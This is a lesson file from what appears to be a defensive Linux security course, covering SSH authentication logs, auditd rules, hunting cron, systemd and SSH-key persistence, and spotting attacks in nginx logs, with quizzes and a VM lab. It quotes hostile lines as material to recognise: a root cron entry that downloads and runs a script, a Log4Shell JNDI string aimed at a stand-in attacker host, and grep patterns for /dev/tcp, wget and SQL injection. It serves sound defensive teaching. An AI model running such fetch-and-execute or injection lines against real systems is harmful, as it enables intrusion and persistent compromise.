/* Lap: Linux for defenders (s3). Security track. Rich format. */
window.PIT_NEW=window.PIT_NEW||[];
window.PIT_NEW.push({
id:"s3",track:"sec",name:"Linux for defenders",
goal:"Read auth.log, journald and auditd on a Linux server; find cron, systemd and SSH-key persistence; and spot attacks in web-server access logs.",
res:[["auditd and audit.rules man pages (man7.org)","https://man7.org/linux/man-pages/man7/audit.rules.7.html"],["ausearch man page","https://man7.org/linux/man-pages/man8/ausearch.8.html"],["journalctl man page","https://man7.org/linux/man-pages/man1/journalctl.1.html"],["Arch Wiki: Audit framework","https://wiki.archlinux.org/title/Audit_framework"],["MITRE ATT&CK T1053.003 Cron","https://attack.mitre.org/techniques/T1053/003/"],["MITRE ATT&CK T1098.004 SSH Authorized Keys","https://attack.mitre.org/techniques/T1098/004/"],["CISA: Apache Log4j vulnerability guidance","https://www.cisa.gov/news-events/news/apache-log4j-vulnerability-guidance"],["Videos: Linux log analysis for incident response","https://www.youtube.com/results?search_query=linux+log+analysis+incident+response+auth.log+auditd"]],
work:"With your team lead's OK, log in to a Linux server you already have access to and answer, read-only: where do SSH logins get logged, how long are logs kept (logrotate and journald settings), is auditd installed and with which rules, and which users have authorized_keys files. Report gaps to whoever owns the server.",
cards:[
{id:"s3c1",hat:"s",t:"Authentication logs: sshd, sudo and who logged in",
 pred:"A public server shows 40,000 failed SSH logins overnight and one 'Accepted password' at 04:12. Which of those worries you more, and what would you check next?",
 basics:`<p>Linux records logins and privilege use through <b>syslog</b> (files under <code>/var/log</code>) and the <b>systemd journal</b> (read with <code>journalctl</code>). On Debian and Ubuntu, logins go to <code>/var/log/auth.log</code>; on Red Hat, Rocky and Alma, to <code>/var/log/secure</code>. The SSH server is <b>sshd</b>; <b>sudo</b> logs each command run as root. Binary files <code>wtmp</code> (logins) and <code>btmp</code> (failed logins) are read with <code>last</code> and <code>lastb</code>.</p>`,
 why:`<p><b>Mirai, 2016.</b> The Mirai botnet spread by trying a short built-in list of about 60 default username and password pairs over Telnet against internet-connected cameras and routers. In October 2016 it was used in a large denial-of-service attack on the DNS provider Dyn that made many major websites hard to reach in parts of the US and Europe. The source code was published, and copies of the same guess-default-passwords approach still hit every internet-facing SSH and Telnet service.</p><p>For a defender, failed logins on a public server are background noise. <b>The success after the failures is the signal.</b> Telling the two apart quickly is daily SOC work.</p>`,
 how:`<p><b>Lines to recognise</b> (OpenSSH; exact wording varies a little by version):</p>
<table><tbody>
<tr><td><code>Failed password for root from 203.0.113.7 port 51234 ssh2</code></td><td>Wrong password for a real user</td></tr>
<tr><td><code>Failed password for invalid user admin from ...</code> / <code>Invalid user admin from ...</code></td><td>User does not exist: guessing names</td></tr>
<tr><td><code>Accepted password for deploy from 203.0.113.7 ...</code></td><td>Successful password login</td></tr>
<tr><td><code>Accepted publickey for deploy from ... ssh2: ED25519 SHA256:abc...</code></td><td>Key login; the fingerprint identifies which key</td></tr>
<tr><td><code>sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash</code></td><td>deploy ran a root shell via sudo</td></tr>
<tr><td><code>useradd[1234]: new user: name=backup2, UID=1002 ...</code></td><td>Account created</td></tr>
</tbody></table>
<p><b>The journal</b> stores the same messages with structured fields. <code>journalctl -u ssh</code> (Ubuntu's unit is <code>ssh</code>; on Red Hat it is <code>sshd</code>), <code>journalctl _COMM=sudo</code>, <code>--since "2026-12-20 04:00"</code>. It only survives reboots if <code>/var/log/journal</code> exists (persistent storage).</p>
<p><b>Triage questions for a success</b>: is the source IP known (office, VPN, bastion)? Is this user normally logging in with a password, or always with a key? What time is normal? What did the session do next (sudo, new users, downloads)? <code>last -Fw</code> shows session start and end.</p>
<p><b>Retention</b>: logrotate usually keeps 4 weekly files (<code>auth.log.1</code>, <code>auth.log.2.gz</code>...). Search them all with <code>zgrep</code>.</p>`,
 code:[{t:"Failed vs successful SSH logins (read-only)",src:`# top sources of failures, across rotated logs
sudo zgrep -h 'Failed password' /var/log/auth.log* | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -rn | head
# every successful login: method, user, source
sudo zgrep -hE 'Accepted (password|publickey)' /var/log/auth.log* | awk '{print $1,$2,$3,$7,$9,$11}' | sort | tail -20
# did any IP that failed many times later succeed?
sudo zgrep -h 'Failed password' /var/log/auth.log* | grep -oE 'from [0-9.]+' | awk '{print $2}' | sort -u > /tmp/bad.txt
sudo zgrep -h 'Accepted' /var/log/auth.log* | grep -F -f /tmp/bad.txt
# the same from the journal, with precise times
journalctl -u ssh --since "-24h" -o short-iso | grep -E 'Accepted|Failed' | tail
# sudo commands, and recent sessions
journalctl _COMM=sudo --since "-7 days" -o short-iso | grep COMMAND | tail
last -Fw | head; sudo lastb -Fw | head`,note:"On RHEL-family systems use /var/log/secure and the sshd unit. The awk field numbers assume the classic syslog timestamp; check one line first."}],
 breaks:[
 ["auth.log doesn't exist","RHEL-family distro, or rsyslog not installed (journal only)","Use /var/log/secure or journalctl -u sshd"],
 ["Logs end at the last reboot","Journal not persistent and no rsyslog","<code>ls /var/log/journal</code>; create it (or set Storage=persistent) and ship logs off the box"],
 ["Success from an IP that brute-forced","Weak or reused password guessed","Treat as a likely compromise: check the session's commands, new users, keys, cron; disable password auth"],
 ["Huge failure volume hides everything","Internet background scanning","Filter it out of triage; alert on success-after-failure and on logins from unexpected sources instead"],
 ["Attacker deleted lines from auth.log","Root can edit local files","Compare with the journal and the SIEM copy; gaps in timestamps and a truncated file are evidence themselves"]],
 prod:`<p>Teams disable SSH password logins (<code>PasswordAuthentication no</code>), allow SSH only from a bastion or VPN, and ship auth logs to a SIEM in near real time so an attacker with root cannot quietly rewrite history. fail2ban or sshguard block repeat offenders, which cuts noise but is not a defence against a single correct guess.</p><p>Trade-off: blocking by IP is cheap but attackers rotate addresses. Key-only auth plus MFA on the bastion removes the risk instead of filtering it.</p>`,
 apply:`<p>On the lab victim VM, find the brute-force source, whether it succeeded, the exact time of the successful login, and the first five commands run with sudo in that session.</p>`,
 quiz:[{q:"'Failed password for invalid user oracle from 198.51.100.4' means what?",o:["Oracle's password is wrong","Someone tried a user name that doesn't exist on this server","The oracle database is down","A key login failed"],a:1,w:"'invalid user' means the account doesn't exist: the attacker is guessing names."},
  {q:"Which finding needs action first?",o:["30,000 failed logins from 400 IPs","One 'Accepted password for root' from an IP that had 2,000 failures","A 'Failed publickey' line","Rotated log files"],a:1,w:"A success after brute force is a probable compromise. The failures alone are routine internet noise."},
  {q:"journalctl shows nothing before this morning's reboot. Why?",o:["sshd was down","The journal is stored in memory only (no /var/log/journal)","Logs are encrypted","Time zone"],a:1,w:"Without persistent storage the journal lives in /run and is lost at reboot."}],
 watch:"linux auth.log ssh brute force analysis journalctl last lastb"},

{id:"s3c2",hat:"s",t:"auditd: recording what processes do",
 pred:"auth.log shows who logged in. What can't it tell you about what that person then did, and where would you get it?",
 basics:`<p><b>auditd</b> is the Linux audit daemon. The kernel's audit system can record <b>system calls</b> (like running a program, <code>execve</code>) and <b>file access</b> (like writing to <code>/etc/passwd</code>) that match rules you set. auditd writes them to <code>/var/log/audit/audit.log</code>. You search with <code>ausearch</code> and summarise with <code>aureport</code>.</p>`,
 why:`<p>A generic scenario (not a named incident): a web server is compromised through a vulnerable plugin. auth.log is clean, because the attacker never logged in; they ran commands as the <code>www-data</code> user through the web application. Only audit records of <code>execve</code> show <code>/bin/sh -c curl ... | sh</code> run by <code>www-data</code>, the downloaded file, and the write to a crontab. Without auditd (or an EDR agent), the server would only show the end result.</p><p>Compliance standards such as PCI DSS require audit trails of administrative actions and access to security-relevant files, and auditd is how most Linux teams meet that requirement without buying an agent.</p>`,
 how:`<p><b>Rules</b> live in <code>/etc/audit/rules.d/*.rules</code>, compiled by <code>augenrules</code>. Two kinds:</p>
<ul><li><b>Watch</b> a file: <code>-w /etc/passwd -p wa -k identity</code> (write or attribute change, tagged with key "identity").</li>
<li><b>Syscall</b> rule: <code>-a always,exit -F arch=b64 -S execve -k exec</code> (every program start on 64-bit). Add <code>-F arch=b32</code> too, or 32-bit calls slip past.</li></ul>
<p><b>A record</b> for one event spans several lines sharing a serial number: <code>SYSCALL</code> (who, what syscall, success), <code>EXECVE</code> (arguments, sometimes hex-encoded), <code>CWD</code>, <code>PATH</code>, <code>PROCTITLE</code>. <code>ausearch -i</code> joins and decodes them.</p>
<p><b>Key fields</b>: <code>auid</code> (audit user ID: the user who originally logged in, kept even after sudo or su; 4294967295 means "unset", typical for services), <code>uid</code>/<code>euid</code> (current identity), <code>exe</code>, <code>comm</code>, <code>success</code>, <code>key</code>.</p>
<p><b>Cost</b>: logging every execve on a busy build server can produce millions of lines a day and measurable CPU load. Filter with <code>-F auid&gt;=1000 -F auid!=unset</code> to record only human-started processes, and exclude known-noisy programs.</p>
<p><b>Containers</b>: the audit system belongs to the host kernel. You cannot run a separate auditd per container; audit on the host and filter by container, or use an eBPF-based tool (Falco, Tetragon).</p>`,
 code:[{t:"A small, useful rule set (lab VM: /etc/audit/rules.d/50-pitstop.rules)",src:`## identity and auth files
-w /etc/passwd -p wa -k identity
-w /etc/shadow -p wa -k identity
-w /etc/group -p wa -k identity
-w /etc/sudoers -p wa -k priv
-w /etc/sudoers.d/ -p wa -k priv
## persistence locations (card 3)
-w /etc/crontab -p wa -k persist
-w /etc/cron.d/ -p wa -k persist
-w /var/spool/cron/ -p wa -k persist
-w /etc/systemd/system/ -p wa -k persist
-w /root/.ssh/ -p wa -k persist
## programs started by real users (not daemons), both ABIs
-a always,exit -F arch=b64 -S execve -F auid>=1000 -F auid!=unset -k exec
-a always,exit -F arch=b32 -S execve -F auid>=1000 -F auid!=unset -k exec
## programs started by the web server user (uid 33 on Debian/Ubuntu)
-a always,exit -F arch=b64 -S execve -F uid=33 -k web_exec`,note:"Load with sudo augenrules --load and confirm with sudo auditctl -l. Real baselines (for example the rules shipped in the audit package's examples, or Neo23x0's auditd rules on GitHub) are longer."},
 {t:"Search and summarise",src:`sudo ausearch -k identity -i --start today          # who touched passwd/shadow/group
sudo ausearch -k web_exec -i | grep -E 'proctitle|exe=' | tail -20
sudo ausearch -k exec -i -ua 1001 --start recent     # what user 1001 ran (by auid)
sudo aureport -au --summary -i                       # authentication summary
sudo aureport -x --summary -i | head                 # most-run executables
sudo ausearch -m USER_LOGIN,USER_AUTH --success no -i | tail   # failed logins seen by audit`,note:"-i interprets numeric IDs and hex arguments into readable names. Without it, EXECVE arguments with spaces show as hex."}],
 breaks:[
 ["Rule added but nothing logged","Only b64 rule on a system running 32-bit binaries, or rules not loaded","<code>auditctl -l</code> to see loaded rules; add the b32 twin; run augenrules --load"],
 ["audit.log grows by gigabytes","Unfiltered execve rule on a busy host","Filter by auid, exclude noisy exe paths, raise log rotation in auditd.conf"],
 ["auid shows 'unset' for the attacker's commands","Commands ran from a daemon (web server), not a login","Expected for web-shell activity: pivot on uid=33 or the parent process"],
 ["Audit rules disappear after reboot","Added with auditctl only (runtime)","Put them in /etc/audit/rules.d/ and use augenrules"],
 ["'Error sending add rule request (Operation not permitted)'","Rules locked with -e 2 (immutable), or running inside a container","Change rules and reboot if immutable; audit from the host kernel, not a container"]],
 prod:`<p>Many teams ship audit.log to the SIEM with the Wazuh agent, Elastic's Auditbeat or Elastic Agent, or Splunk, and use vendor rule sets mapped to ATT&CK. Larger fleets increasingly use EDR agents or eBPF tools (Falco, Tetragon, osquery) that give similar visibility with richer context and less tuning.</p><p>Trade-off: auditd is built in, free and accepted by auditors, but noisy and hard to read. Setting <code>-e 2</code> makes rules immutable until reboot, which stops an attacker with root from quietly turning auditing off, at the cost of needing a reboot to change rules.</p>`,
 apply:`<p>On the lab VM, load the rule set above, then run the replay script that simulates a web-shell session. Use ausearch to list every command run by the web server user, in order, and the files touched under the persist key.</p>`,
 quiz:[{q:"A user logs in as alice and runs 'sudo su -'. In audit records of root's later commands, which field still identifies alice?",o:["uid","euid","auid","pid"],a:2,w:"auid is set at login and survives sudo and su, which is exactly why investigators use it."},
  {q:"Why include both arch=b64 and arch=b32 execve rules?",o:["Duplicates are required","32-bit system calls on a 64-bit kernel use different numbers and would be missed","b32 is faster","For containers"],a:1,w:"Attackers can run 32-bit binaries to slip past a b64-only rule."},
  {q:"Commands run through a PHP web shell show auid=unset. What does that tell you?",o:["auditd is broken","They ran from a service process, not a login session","The attacker is root","They were blocked"],a:1,w:"Web server processes start at boot, not from a login, so they have no audit user ID. Pivot on uid (www-data) instead."}],
 watch:"auditd linux tutorial ausearch aureport rules incident response"},

{id:"s3c3",hat:"s",t:"Hunting persistence: cron, systemd and SSH keys",
 pred:"You kicked an attacker off a server and changed every password. Name four ways they could still get back in tomorrow without a password.",
 basics:`<p><b>Persistence</b> is how attackers survive reboots, password changes and cleanup. On Linux the usual places are: <b>cron</b> (scheduled commands), <b>systemd</b> units (services and timers that start at boot), <b>SSH authorized_keys</b> (a key that logs in without a password), new or modified <b>user accounts</b>, and shell startup files like <code>.bashrc</code>. Finding them is called a persistence hunt.</p>`,
 why:`<p>Cryptomining campaigns against Linux servers and containers, such as those security vendors have documented under names like Kinsing and TeamTNT, commonly install <b>cron jobs</b> that re-download the miner every few minutes and add the attackers' <b>SSH keys</b>. Teams that delete the miner process without removing the cron entry see it return minutes later.</p><p>The general lesson from many incident reports: <b>removing the malware is not removing the attacker</b>. Every persistence location must be checked before a host is called clean, or it is rebuilt from a known-good image.</p>`,
 how:`<p><b>Where to look</b> (ATT&CK technique in brackets):</p>
<table><tbody>
<tr><td>Cron [T1053.003]</td><td><code>/etc/crontab</code>, <code>/etc/cron.d/</code>, <code>/etc/cron.{hourly,daily,weekly,monthly}/</code>, per-user <code>/var/spool/cron/crontabs/</code> (Debian) or <code>/var/spool/cron/</code> (RHEL); also <code>at</code> jobs</td></tr>
<tr><td>systemd [T1543.002, T1053.006]</td><td><code>/etc/systemd/system/</code>, <code>/usr/lib/systemd/system/</code>, user units in <code>~/.config/systemd/user/</code>; timers (<code>systemctl list-timers --all</code>)</td></tr>
<tr><td>SSH keys [T1098.004]</td><td><code>~/.ssh/authorized_keys</code> for every user including root and service accounts; <code>AuthorizedKeysFile</code> in sshd_config may point elsewhere</td></tr>
<tr><td>Accounts [T1136.001]</td><td>New lines in <code>/etc/passwd</code>, any extra <b>UID 0</b> account, users with a shell who shouldn't have one, new sudoers entries</td></tr>
<tr><td>Shell startup [T1546.004]</td><td><code>~/.bashrc</code>, <code>~/.profile</code>, <code>/etc/profile.d/</code></td></tr>
<tr><td>Preload and others</td><td><code>/etc/ld.so.preload</code> (should normally not exist), rc.local, PAM modules, kernel modules</td></tr>
</tbody></table>
<p><b>How to judge an entry</b>: compare against a known-good baseline or a fresh install of the same image; check modification times (<code>stat</code>), but remember attackers can fake mtime, while ctime is harder to fake; check whether the file belongs to a package (<code>dpkg -S FILE</code> / <code>rpm -qf FILE</code>, and <code>debsums</code> / <code>rpm -V</code> to verify package files).</p>
<p><b>Red flags in content</b>: commands that download and pipe to a shell (<code>curl ... | sh</code>, <code>wget -q -O- ...</code>), Base64 blobs, files in <code>/tmp</code>, <code>/dev/shm</code> or hidden dot-directories, binaries with random names, and <code>@reboot</code> entries.</p>`,
 code:[{t:"Persistence sweep (read-only, run as root on the suspect host)",src:`echo "== cron"; ls -la /etc/cron* /var/spool/cron* 2>/dev/null; cat /etc/crontab
for u in $(cut -d: -f1 /etc/passwd); do c=$(crontab -l -u "$u" 2>/dev/null | grep -v '^#'); [ -n "$c" ] && echo "-- $u" && echo "$c"; done
echo "== systemd units changed in the last 30 days"
find /etc/systemd/system /usr/lib/systemd/system /home/*/.config/systemd -type f -newermt '-30 days' -ls 2>/dev/null
systemctl list-timers --all --no-pager
echo "== ssh keys"; for f in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do [ -f "$f" ] && echo "-- $f" && ssh-keygen -lf "$f"; done
echo "== accounts"; awk -F: '$3==0{print "UID0:",$1}' /etc/passwd; awk -F: '$7!~/(nologin|false)$/{print $1,$7}' /etc/passwd
echo "== preload and startup"; ls -la /etc/ld.so.preload 2>/dev/null; grep -lE 'curl|wget|base64|/dev/tcp' /etc/profile.d/* /root/.bashrc /home/*/.bashrc 2>/dev/null
echo "== suspicious locations"; ls -la /tmp /dev/shm /var/tmp | grep -vE '^total'`,note:"ssh-keygen -lf prints each key's fingerprint and comment, which you can match against 'Accepted publickey' lines in auth.log."},
 {t:"Is this file part of a package, and has it been changed?",src:`dpkg -S /usr/lib/systemd/system/cron.service      # which package owns it (Debian/Ubuntu)
sudo debsums -s 2>/dev/null | head                  # package files whose checksums changed
rpm -qf /usr/lib/systemd/system/crond.service       # RHEL family
sudo rpm -Va | grep -E '^..5' | head                # files whose content changed
stat /etc/cron.d/sysupdate                           # mtime vs ctime`,note:"A unit file not owned by any package and created recently deserves a close look."}],
 breaks:[
 ["Miner process keeps coming back after kill","A cron job or systemd timer restarts it","<code>crontab -l -u USER</code>, <code>systemctl list-timers</code>; remove the entry and the file, then hunt for more"],
 ["Attacker logs in again after password reset","SSH key added to authorized_keys","Check every user's authorized_keys; compare fingerprints with auth.log 'Accepted publickey'"],
 ["Nothing found but host still beacons out","Persistence in a less common place (PAM, ld.so.preload, kernel module) or a rootkit hiding files","Check from a trusted boot or the disk image; when in doubt, rebuild from a known-good image"],
 ["Every unit looks suspicious","No baseline of what's normal on this image","Diff against a fresh instance of the same image or the config-management definition"]],
 prod:`<p>Mature teams treat servers as cattle: a compromised host is rebuilt from a known-good image, and persistence hunting is done on a copy for the investigation. File integrity monitoring (Wazuh syscheck, AIDE, osquery) alerts when cron, systemd or authorized_keys files change, which turns persistence hunting from a manual sweep into an alert.</p><p>Trade-off: rebuilding is safest but loses evidence unless you image first. Capture the disk and memory, then rebuild.</p>`,
 apply:`<p>The lab victim VM has five planted persistence mechanisms. Find all five with the sweep above, record each one's path, content, owner, timestamps and ATT&CK ID, and say how you would remove it safely.</p>`,
 quiz:[{q:"A root cron line reads '*/5 * * * * curl -fsSL http://203.0.113.50/k.sh | sh'. What does it do?",o:["Backs up the system","Every 5 minutes downloads a script from that IP and runs it as root","Updates curl","Nothing; it's commented"],a:1,w:"A classic re-infection cron entry. Remove it, block the IP, and look for what k.sh installed."},
  {q:"You find a second account with UID 0 named 'sysadm'. Why is that serious?",o:["UID 0 is a normal user ID","UID 0 means root privileges, whatever the name","It's a service account","It only matters on Windows"],a:1,w:"Any account with UID 0 is root. An extra one is a well-known backdoor."},
  {q:"Which check helps tell a legitimate systemd unit from a planted one?",o:["File size","Whether a package owns it (dpkg -S / rpm -qf) and whether its checksum matches","Its colour in ls","The unit's description text"],a:1,w:"Unowned, recently created units, or package files with changed checksums, stand out."}],
 watch:"linux persistence hunting cron systemd ssh authorized_keys incident response"},

{id:"s3c4",hat:"s",t:"Attacks in web-server logs",
 pred:"An nginx access log has 2 million lines from yesterday. Without a SIEM, how would you find the few requests that were attacks, and how would you tell a scan from a successful exploit?",
 basics:`<p>Web servers (nginx, Apache) write an <b>access log</b> line per request: client IP, time, method and path, status code, response size, referrer and user agent. This is the <b>combined</b> log format. The <b>error log</b> records problems. Because most attacks on servers come through the website, the access log is often the first evidence.</p>`,
 why:`<p><b>Log4Shell, December 2021</b> (CVE-2021-44228). A flaw in the Java logging library Log4j let attackers run code on a server just by getting it to log a string like <code>&#36;{jndi:ldap://attacker.example/a}</code>, for example in a User-Agent header. Within hours of public disclosure, internet-wide scanning began, and defenders all over the world grepped their web logs for <code>jndi:</code>. CISA called it one of the most serious vulnerabilities it had seen and published ongoing guidance.</p><p>The lesson for analysts: an attack string in a log shows someone <b>tried</b>. You still need other evidence (an outbound connection to the attacker's server, a new process, a status code and response size that differ from normal) to say it <b>worked</b>.</p>`,
 how:`<p><b>A combined-format line</b>:</p>
<pre>198.51.100.23 - - [20/Dec/2026:04:12:09 +0000] "GET /index.php?id=1%27%20UNION%20SELECT HTTP/1.1" 200 5123 "-" "sqlmap/1.7"</pre>
<p>Fields: client IP, identity, user, time, request line, status, bytes, referrer, user agent. Behind a load balancer or CDN, the first field is the proxy; the real client is in <code>X-Forwarded-For</code> if the log format includes it.</p>
<p><b>What attacks look like</b>:</p>
<table><tbody>
<tr><td>SQL injection</td><td><code>' OR 1=1</code>, <code>UNION SELECT</code>, <code>sleep(</code>, URL-encoded <code>%27</code></td></tr>
<tr><td>Path traversal / LFI</td><td><code>../../etc/passwd</code>, <code>%2e%2e%2f</code></td></tr>
<tr><td>Command injection</td><td><code>;id</code>, <code>|wget</code>, <code>$(</code>, backtick-encoded payloads</td></tr>
<tr><td>Scanners</td><td>User agents like sqlmap, Nikto, Nuclei, zgrab; bursts of 404s for <code>/wp-login.php</code>, <code>/.env</code>, <code>/.git/config</code></td></tr>
<tr><td>Web shell use</td><td>Repeated POSTs to an odd file in an upload folder (<code>/uploads/x.php</code>) returning 200 with varying sizes</td></tr>
<tr><td>Log4Shell-style</td><td><code>jndi:</code> anywhere in path, headers or user agent, often obfuscated</td></tr>
</tbody></table>
<p><b>Scan or success?</b> Look at the status and size. 404 for <code>/.env</code> = they looked, nothing there. 200 for <code>/.env</code> with a few hundred bytes = you probably leaked secrets. A SQL injection URL returning 500 errors then a 200 with a much larger response than normal is a strong hint data came back. Then confirm on the server: new files in the web root, processes run by www-data (auditd), outbound connections.</p>`,
 code:[{t:"Fast triage of an access log with standard tools",src:`LOG=/var/log/nginx/access.log
# requests per status code, and top client IPs
awk '{print $9}' $LOG | sort | uniq -c | sort -rn
awk '{print $1}' $LOG | sort | uniq -c | sort -rn | head
# known scanner user agents
grep -iE 'sqlmap|nikto|nuclei|zgrab|masscan|gobuster|dirbuster' $LOG | awk '{print $1}' | sort | uniq -c | sort -rn
# attack patterns (decoded and encoded forms)
grep -iE "union(%20|\\+| )select|%27|' or|\\.\\./|%2e%2e|/etc/passwd|jndi:|/bin/(ba)?sh|cmd=|exec\\(" $LOG | tail -50
# sensitive files that returned 200 (not just probed)
awk '$9==200' $LOG | grep -E '/\\.env|/\\.git/|wp-config|phpinfo|/backup'
# POSTs to files in upload folders (possible web shell)
awk '$6=="\\"POST" && $7 ~ /upload/ {print $1, $4, $7, $9, $10}' $LOG | sort | uniq -c | sort -rn | head`,note:"Grepping finds candidates; it does not prove success. For each hit, check status, size and what the server did afterwards."},
 {t:"Everything one suspicious IP did, as a timeline",src:`IP=198.51.100.23
zgrep -h "^$IP " /var/log/nginx/access.log* | sort -k4,4 | awk '{print $4, $6, $7, $9, $10}' | head -100
# what the server logged in its error log around the same time
grep -h "$IP" /var/log/nginx/error.log* | tail -20`,note:"The first request from an attacker IP is often a scan; the interesting part is the first request whose status or size changes."}],
 breaks:[
 ["All requests come from 10.0.x.x","Logging the load balancer, not the client","Add $http_x_forwarded_for to the nginx log_format (and trust it only from your proxies)"],
 ["grep finds nothing for an attack you know happened","Payload was URL-encoded, double-encoded or in a POST body (not logged)","Search encoded forms; enable request-body logging only temporarily and carefully, or use a WAF log"],
 ["Thousands of hits for /wp-login.php on a non-WordPress site","Internet scanners","Noise: 404s. Only worry if the status is 200 or the path exists"],
 ["Attack string in the logs, team declares a breach","Attempt confused with success","Check status, size, error log, new files, processes and outbound connections before deciding"]],
 prod:`<p>Production teams ship access logs to a SIEM or log platform, put a WAF (ModSecurity with the OWASP Core Rule Set, or a CDN WAF) in front, and alert on WAF blocks plus 5xx spikes. During a new mass-exploited vulnerability (like Log4Shell), the SOC runs retro-hunts across historical logs for the indicator, then checks matching hosts for follow-on activity.</p><p>Trade-off: logging full request bodies catches more attacks but stores passwords and personal data. Most teams log headers and paths only, and rely on the WAF and application logs for body inspection.</p>`,
 apply:`<p>The lab includes a day of nginx logs with about 50,000 lines and four planted attacks. Find each attack, the source IP, whether it was a scan or succeeded (with your evidence), and write a short timeline for the one that succeeded.</p>`,
 quiz:[{q:"A request for /.git/config returns 200 with 312 bytes. What does it mean?",o:["A harmless scan","Your Git metadata is publicly readable; source code and secrets may be exposed","The server blocked it","Git is broken"],a:1,w:"200 with content means the file was served. Attackers can rebuild the repository from an exposed .git folder."},
  {q:"Your log shows only 10.0.0.5 as the client for every request. Why?",o:["One user is very busy","A load balancer or proxy sits in front, and the real client IP isn't logged","An attack","IPv6"],a:1,w:"Log X-Forwarded-For (from trusted proxies only) to see real clients."},
  {q:"You find 'jndi:ldap' in a User-Agent with status 200. What do you need before calling it a compromise?",o:["Nothing, it's proven","Evidence of follow-on activity: an outbound LDAP/HTTP connection from the server, new processes or files","A second request","The attacker's name"],a:1,w:"The log proves an attempt. Success needs evidence that the server acted on it."}],
 watch:"web server access log analysis attacks sql injection log4shell detection"}
],
lab:{t:"Investigate a compromised Linux web server",where:"~/pitstop-labs/sec/s3",
 pred:"Before starting: the victim is a web server that an attacker reached through a vulnerable upload form. Predict, in order, the three log sources that will give you the most useful evidence, and what you expect each to show.",
 setupNote:`<p>Runs on 8 GB RAM (the VM uses 2 GB). <b>up.sh</b> starts one Linux VM with Vagrant (VirtualBox or libvirt): <b>victim</b>, Ubuntu 22.04, at 192.168.56.20 on a host-only network, with nginx, PHP-FPM, OpenSSH (password login deliberately on for the lab), auditd with the card 2 rule set, persistent journald, and plain local logs (no SIEM yet). A VM is used because auditd needs its own kernel; it does not work properly inside a container. During provisioning, <b>up.sh</b> replays a scripted intrusion from the host against the VM only: an SSH brute force from a fake source address, a successful login, a web-shell upload and commands through it, and five persistence mechanisms. It also copies in a recorded day of nginx access logs (about 50,000 lines) with planted attacks. <b>check.sh</b> reads your <code>findings.yml</code> and compares it with the planted answers (source IPs, the successful login time, the five persistence paths, the successful web attack), and checks that the audit rules are loaded on the VM.</p>`,
 setup:`cd ~/pitstop-labs/sec/s3 && ./up.sh
vagrant ssh victim          # or: ssh analyst@192.168.56.20 (password in README.md)
# write your answers in ~/pitstop-labs/sec/s3/findings.yml (template provided)`,
 steps:[
 {s:"Authentication: find the SSH brute force, whether it succeeded, the time of the successful login (UTC), and what the session did with sudo.",ok:"findings.yml has the brute-force source, the successful user, the exact login time and the sudo commands.",h:["<code>zgrep 'Failed password' /var/log/auth.log*</code> then check those IPs for 'Accepted'.","<code>journalctl _COMM=sudo -o short-iso</code>"]},
 {s:"auditd: list every command the web server user ran, in order, and the files touched under the persist and identity keys.",ok:"A command list for uid 33 with timestamps, and the persistence file paths written via auditd.",h:["<code>sudo ausearch -k web_exec -i</code>","<code>sudo ausearch -k persist -i | grep -E 'name=|exe='</code>"]},
 {s:"Persistence: run the sweep and find all five planted mechanisms. For each: path, what it does, ATT&CK ID, and how you would remove it.",ok:"Five entries in findings.yml with paths and ATT&CK IDs.",h:["One is an SSH key on a service account, not root.","One is a systemd timer, not a service.","Check for UID 0 accounts."]},
 {s:"Web logs: in /lab/weblogs/access.log find the four planted attacks; mark each as scan or success, with evidence.",ok:"Four attacks listed with source IP, type, and scan/success verdict and reason.",h:["Look at status and size, not just patterns.","Only one succeeded: it led to the web shell you found through auditd."]},
 {s:"Write report.md: one-paragraph verdict, then a UTC timeline joining auth, audit and web evidence, then containment and clean-up steps. Run ./check.sh.",ok:"./check.sh passes all checks.",h:["Use UTC everywhere; nginx logs here are in +0000, auth.log in the VM's local time (set to UTC in this lab, but verify with timedatectl)."]}
 ],
 accept:["findings.yml complete and passing ./check.sh","report.md with verdict, joined timeline and clean-up plan","A personal one-page Linux triage cheat sheet: where each log lives and the one command you'd run first"],
 stretch:"Install osquery on the victim and write three queries that find the same persistence (crontab, authorized_keys, systemd units). Compare effort with the shell sweep.",
 done:"Paste the five persistence paths with ATT&CK IDs, the successful attack's source and time, and your verdict paragraph."},
boss:["Explain auid, uid and euid in audit records, and why auid matters when someone uses sudo.","List eight Linux persistence locations an attacker might use and the command to check each.","Given an attack string in an access log, explain how you would decide whether it was only a scan or a successful exploit, naming at least three pieces of evidence."]
});
